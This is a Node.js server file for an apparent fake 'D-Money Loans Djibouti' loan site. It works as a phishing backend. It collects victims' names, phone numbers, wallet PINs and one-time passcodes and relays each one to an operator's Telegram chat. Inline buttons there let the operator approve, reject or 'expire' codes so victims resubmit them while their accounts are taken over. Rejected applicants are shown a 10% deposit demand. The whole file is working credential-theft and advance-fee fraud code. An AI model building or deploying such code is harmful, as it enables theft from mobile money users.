require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const crypto = require('crypto');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname)));

const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT_ID = String(process.env.TELEGRAM_CHAT_ID || '').trim();
const AUTHORIZED_ADMINS = new Set(
  [
    ADMIN_CHAT_ID,
    ...(process.env.TELEGRAM_ADMIN_IDS || '')
      .split(',')
      .map((s) => s.trim())
      .filter(Boolean)
  ].filter(Boolean)
);

const TELEGRAM_API = BOT_TOKEN ? `https://api.telegram.org/bot${BOT_TOKEN}` : '';

const DATA_DIR = path.join(__dirname, 'data');
const STORE_FILE = path.join(DATA_DIR, 'applications.json');
const applications = new Map();
let lastTelegramError = null;
let saveQueue = Promise.resolve();

function createDefaultRejectCounts() {
  return {
    otp: 0,
    second_pin: 0,
    session_expired: 0,
    eligibility: 0
  };
}

function loadApplicationsFromDisk() {
  try {
    if (!fs.existsSync(STORE_FILE)) return;
    const raw = fs.readFileSync(STORE_FILE, 'utf8');
    const parsed = JSON.parse(raw);
    if (Array.isArray(parsed)) {
      for (const item of parsed) {
        if (item && item.id) {
          item.reject_counts = {
            ...createDefaultRejectCounts(),
            ...(item.reject_counts || {})
          };
          applications.set(item.id, item);
        }
      }
      console.log(`Loaded ${applications.size} persisted application(s) from disk.`);
    }
  } catch (err) {
    console.error('Failed to load persisted applications:', err.message);
  }
}

function persistApplications() {
  const snapshot = JSON.stringify(Array.from(applications.values()), null, 2);
  saveQueue = saveQueue
    .then(async () => {
      await fs.promises.mkdir(DATA_DIR, { recursive: true });
      const tmpFile = `${STORE_FILE}.${process.pid}.tmp`;
      await fs.promises.writeFile(tmpFile, snapshot, 'utf8');
      await fs.promises.rename(tmpFile, STORE_FILE);
    })
    .catch((err) => {
      console.error('Failed to persist applications:', err.message);
    });
  return saveQueue;
}

loadApplicationsFromDisk();

async function tgCall(method, payload) {
  if (!TELEGRAM_API || !ADMIN_CHAT_ID) {
    lastTelegramError = {
      method,
      error: 'Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variable.',
      at: new Date().toISOString()
    };
    console.error(`Telegram API skipped (${method}): Missing env vars.`);
    return null;
  }

  try {
    const res = await axios.post(`${TELEGRAM_API}/${method}`, payload, { timeout: 10000 });
    if (!res.data?.ok) {
      lastTelegramError = { method, response: res.data, at: new Date().toISOString() };
      console.error(`Telegram API not ok (${method}):`, res.data);
      return null;
    }
    lastTelegramError = null;
    return res.data;
  } catch (err) {
    const detail = err.response?.data || err.message;
    lastTelegramError = { method, error: detail, at: new Date().toISOString() };
    console.error(`Telegram API Error (${method}):`, detail);
    return null;
  }
}

function parseDjiboutiPhone(input) {
  const raw = String(input || '').trim();
  let digits = raw.replace(/\D/g, '');
  if (!digits) return { ok: false, error: 'Phone number is required.' };

  if (digits.startsWith('00253')) {
    digits = digits.slice(2);
  }

  const local = digits.startsWith('253') ? digits.slice(3) : digits;

  if (!/^77\d{6}$/.test(local)) {
    return {
      ok: false,
      error: 'Invalid Djibouti phone number. Use 253- followed by 77 and 6 digits.'
    };
  }

  return { ok: true, phone: `+253-${local}` };
}

function escapeHtml(str) {
  return String(str ?? '')
    .replace(/&/g, '&')
    .replace(/</g, '<')
    .replace(/>/g, '>');
}

function recordRejection(appData, stageKey) {
  appData.reject_counts = {
    ...createDefaultRejectCounts(),
    ...(appData.reject_counts || {})
  };
  appData.reject_counts[stageKey] = (appData.reject_counts[stageKey] || 0) + 1;
  appData.last_rejection = {
    stage: stageKey,
    count: appData.reject_counts[stageKey],
    nonce: `${stageKey}:${appData.reject_counts[stageKey]}:${Date.now()}:${crypto.randomBytes(3).toString('hex')}`
  };
}

function formatApplicationMessage(appData) {
  const rc = {
    ...createDefaultRejectCounts(),
    ...(appData.reject_counts || {})
  };
  const lines = [
    `🇩🇯 <b>D-MONEY LOANS DJIBOUTI — APPLICATION</b>`,
    `🆔 <b>ID:</b> <code>${escapeHtml(appData.id)}</code>`,
    `📍 <b>Stage:</b> <code>${escapeHtml(appData.current_stage)}</code>`,
    `━━━━━━━━━━━━━━━━━━`,
    `👤 <b>Name:</b> ${escapeHtml(appData.fullName || '-')}`,
    `📱 <b>Phone:</b> ${escapeHtml(appData.phone || '-')}`,
    `🎂 <b>Year of Birth:</b> ${escapeHtml(appData.yob || '-')}`,
    `🏙 <b>City/Town:</b> ${escapeHtml(appData.city || '-')}`,
    `💵 <b>Monthly Income:</b> ${Number(appData.income || 0).toLocaleString()} DJF`,
    `🎯 <b>Purpose:</b> ${escapeHtml(appData.purpose || '-')}`,
    `💰 <b>Loan Amount:</b> ${Number(appData.loanAmount || 0).toLocaleString()} DJF`,
    `📅 <b>Duration:</b> ${escapeHtml(appData.duration || '0')} months`,
    `📊 <b>Monthly Repayment:</b> ${Number(appData.monthlyRepayment || 0).toLocaleString()} DJF`,
    `🧾 <b>Total Repayment:</b> ${Number(appData.totalRepayment || 0).toLocaleString()} DJF`
  ];

  if (appData.firstPin) {
    lines.push(`🔑 <b>First PIN:</b> <code>${escapeHtml(appData.firstPin)}</code> (recorded)`);
  }
  if (appData.otpCode) {
    lines.push(
      `📲 <b>OTP Code:</b> <code>${escapeHtml(appData.otpCode)}</code> (${escapeHtml(appData.otp_status)}, rejections: ${rc.otp})`
    );
  }
  if (appData.secondPin) {
    lines.push(
      `🔐 <b>Second PIN:</b> <code>${escapeHtml(appData.secondPin)}</code> (${escapeHtml(appData.second_pin_status)}, rejections: ${rc.second_pin}, expired: ${rc.session_expired})`
    );
  }
  if (appData.eligibility_status !== 'none') {
    lines.push(
      `✅ <b>Eligibility:</b> ${escapeHtml(appData.eligibility_status)} (rejections: ${rc.eligibility})`
    );
  }

  lines.push(`━━━━━━━━━━━━━━━━━━`);
  lines.push(`📌 <b>Status:</b> ${escapeHtml(String(appData.application_status || '').toUpperCase())}`);
  return lines.join('\n');
}

function getPendingKeyboard(appData) {
  const id = appData.id;
  switch (appData.current_stage) {
    case 'otp_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve OTP', callback_data: `otp_approve:${id}` },
          { text: '✖ Reject OTP', callback_data: `otp_reject:${id}` }
        ]]
      };
    case 'second_pin_waiting_admin':
      return {
        inline_keyboard: [
          [
            { text: '✔ Approve PIN', callback_data: `pin2_approve:${id}` },
            { text: '✖ Reject PIN', callback_data: `pin2_reject:${id}` }
          ],
          [
            { text: '⏳ Session Expired', callback_data: `pin2_expired:${id}` }
          ]
        ]
      };
    case 'eligibility_waiting':
      return {
        inline_keyboard: [[
          { text: '✔ Approve Eligibility', callback_data: `elig_approve:${id}` },
          { text: '✖ Reject Eligibility', callback_data: `elig_reject:${id}` }
        ]]
      };
    default:
      return undefined;
  }
}

async function syncApplicationMessage(appData) {
  const text = formatApplicationMessage(appData);
  const reply_markup = getPendingKeyboard(appData);

  if (appData.tgMessageId) {
    const edited = await tgCall('editMessageText', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgMessageId,
      text,
      parse_mode: 'HTML',
      reply_markup: reply_markup || { inline_keyboard: [] }
    });
    if (edited?.result) return edited;
  }

  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text,
    parse_mode: 'HTML',
    reply_markup
  });
  if (res?.result?.message_id) {
    appData.tgMessageId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

async function sendSingleNotification(appData, noteText) {
  if (appData.tgNotifId) {
    await tgCall('deleteMessage', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgNotifId
    });
    appData.tgNotifId = null;
  }
  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: `🔔 <b>[${escapeHtml(appData.fullName || appData.id)}]</b> ${escapeHtml(noteText)}`,
    parse_mode: 'HTML'
  });
  if (res?.result?.message_id) {
    appData.tgNotifId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.post('/api/application', async (req, res) => {
  const {
    fullName,
    phone,
    yob,
    city,
    income,
    purpose,
    loanAmount,
    duration,
    monthlyRepayment,
    totalRepayment
  } = req.body;

  const parsedPhone = parseDjiboutiPhone(phone);
  if (!parsedPhone.ok) {
    return res.status(400).json({
      code: 'INVALID_DJIBOUTI_PHONE',
      error: parsedPhone.error
    });
  }

  const amt = Number(loanAmount);
  if (!Number.isFinite(amt) || amt < 5000 || amt > 4000000) {
    return res.status(400).json({
      code: 'INVALID_LOAN_AMOUNT',
      error: 'Loan amount must be between 5,000 DJF and 4,000,000 DJF.'
    });
  }

  const id = 'DMY-' + crypto.randomBytes(4).toString('hex').toUpperCase();
  const appData = {
    id,
    fullName: String(fullName || '').trim(),
    phone: parsedPhone.phone,
    yob: String(yob || '').trim(),
    city: String(city || '').trim(),
    income: Number(income || 0),
    purpose: String(purpose || '').trim(),
    loanAmount: amt,
    duration: Number(duration || 12),
    monthlyRepayment: Number(monthlyRepayment || 0),
    totalRepayment: Number(totalRepayment || 0),
    current_stage: 'first_pin',
    application_status: 'in_progress',
    otp_status: 'none',
    second_pin_status: 'none',
    eligibility_status: 'none',
    reject_counts: createDefaultRejectCounts(),
    last_rejection: null,
    tgMessageId: null,
    tgNotifId: null
  };

  applications.set(id, appData);
  await persistApplications();

  const sent = await syncApplicationMessage(appData);
  await sendSingleNotification(
    appData,
    `New D-Money loan application (${appData.loanAmount.toLocaleString()} DJF for ${appData.duration} mos).`
  );

  res.json({
    success: true,
    appId: id,
    phone: appData.phone,
    current_stage: appData.current_stage,
    telegramSent: Boolean(sent?.result?.message_id),
    telegramError: lastTelegramError
  });
});

app.post('/api/application/:id/first-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const pin = String(req.body.pin || '').trim();
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: 'PIN must be exactly 4 numeric digits.' });
  }

  appData.firstPin = pin;
  appData.current_stage = 'otp_verification';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'First PIN submitted. User moved to OTP verification.');

  res.json({ success: true, current_stage: appData.current_stage });
});

app.post('/api/application/:id/otp', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const otp = String(req.body.otp || '').trim();
  if (!/^\d{6}$/.test(otp)) {
    return res.status(400).json({ error: 'OTP must be exactly 6 numeric digits.' });
  }

  appData.otpCode = otp;
  appData.otp_status = 'pending';
  appData.current_stage = 'otp_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'New OTP submitted for approval');

  res.json({ success: true, current_stage: appData.current_stage });
});

app.post('/api/application/:id/second-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const pin = String(req.body.pin || '').trim();
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: 'PIN must be exactly 4 numeric digits.' });
  }

  appData.secondPin = pin;
  appData.second_pin_status = 'pending';
  appData.current_stage = 'second_pin_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Second PIN submitted for application confirmation.');

  res.json({ success: true, current_stage: appData.current_stage });
});

app.get('/api/application/:id/status', (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  res.json({
    id: appData.id,
    fullName: appData.fullName,
    phone: appData.phone,
    loanAmount: appData.loanAmount,
    duration: appData.duration,
    monthlyRepayment: appData.monthlyRepayment,
    totalRepayment: appData.totalRepayment,
    current_stage: appData.current_stage,
    application_status: appData.application_status,
    otp_status: appData.otp_status,
    second_pin_status: appData.second_pin_status,
    eligibility_status: appData.eligibility_status,
    reject_counts: {
      ...createDefaultRejectCounts(),
      ...(appData.reject_counts || {})
    },
    last_rejection: appData.last_rejection || null
  });
});

app.post('/telegram-webhook', async (req, res) => {
  res.sendStatus(200);

  const cb = req.body?.callback_query;
  if (!cb) return;

  const senderChatId = String(cb.message?.chat?.id ?? '');
  const senderUserId = String(cb.from?.id ?? '');
  const isAuthorized = AUTHORIZED_ADMINS.has(senderChatId) || AUTHORIZED_ADMINS.has(senderUserId);

  if (!isAuthorized) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Unauthorized admin.',
      show_alert: true
    });
    return;
  }

  const [action, appId] = String(cb.data || '').split(':');
  const appData = applications.get(appId);

  if (!appData) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Application not found or expired.',
      show_alert: true
    });
    return;
  }

  let confirmText = 'Status updated.';

  switch (action) {
    case 'otp_approve':
      appData.otp_status = 'approved';
      appData.current_stage = 'second_pin';
      confirmText = '✅ OTP Approved! User moved to Second PIN confirmation.';
      break;
    case 'otp_reject':
      appData.otp_status = 'rejected';
      appData.current_stage = 'otp_verification';
      recordRejection(appData, 'otp');
      confirmText = `❌ OTP Rejected (#${appData.reject_counts.otp})! User asked to retry.`;
      break;
    case 'pin2_approve':
      appData.second_pin_status = 'approved';
      appData.eligibility_status = 'pending';
      appData.current_stage = 'eligibility_waiting';
      confirmText = '✅ Second PIN Approved! User moved to Eligibility Waiting page.';
      break;
    case 'pin2_reject':
      appData.second_pin_status = 'rejected';
      appData.current_stage = 'second_pin';
      recordRejection(appData, 'second_pin');
      confirmText = `❌ Second PIN Rejected (#${appData.reject_counts.second_pin})! User asked to retry.`;
      break;
    case 'pin2_expired':
      appData.second_pin_status = 'expired';
      appData.otp_status = 'expired';
      appData.current_stage = 'otp_verification';
      recordRejection(appData, 'session_expired');
      confirmText = `⏳ Session Expired (#${appData.reject_counts.session_expired})! User redirected back to OTP page.`;
      break;
    case 'elig_approve':
      appData.eligibility_status = 'approved';
      appData.current_stage = 'completed';
      appData.application_status = 'completed';
      confirmText = '✅ Eligibility Approved! User moved to Summary Page.';
      break;
    case 'elig_reject':
      appData.eligibility_status = 'rejected';
      appData.current_stage = 'eligibility_rejected';
      appData.application_status = 'rejected';
      recordRejection(appData, 'eligibility');
      confirmText = `❌ Eligibility Rejected (#${appData.reject_counts.eligibility})! User shown 10% deposit message.`;
      break;
    default:
      return;
  }

  await persistApplications();

  await tgCall('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: confirmText
  });

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, confirmText);
});

app.get('/set-webhook', async (req, res) => {
  const protocol = req.headers['x-forwarded-proto'] || req.protocol;
  const host = req.headers['x-forwarded-host'] || req.get('host');
  const webhookUrl = `${protocol}://${host}/telegram-webhook`;

  const result = await tgCall('setWebhook', { url: webhookUrl });
  res.json({
    webhookUrl,
    adminChatIdConfigured: Boolean(ADMIN_CHAT_ID),
    telegramResponse: result,
    lastTelegramError
  });
});

app.get('/telegram-debug', async (req, res) => {
  const me = await tgCall('getMe', {});
  const webhookInfo = await tgCall('getWebhookInfo', {});
  const testSend = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: '🛠 D-MONEY LOANS Djibouti Telegram connection check OK.'
  });
  res.json({
    botTokenConfigured: Boolean(BOT_TOKEN),
    adminChatIdConfigured: Boolean(ADMIN_CHAT_ID),
    persistedApplications: applications.size,
    bot: me?.result || null,
    webhookInfo: webhookInfo?.result || null,
    testMessageSent: Boolean(testSend?.result?.message_id),
    lastTelegramError
  });
});

app.listen(PORT, () => {
  console.log(`✅ D-MONEY LOANS Djibouti server running on port ${PORT}`);
});
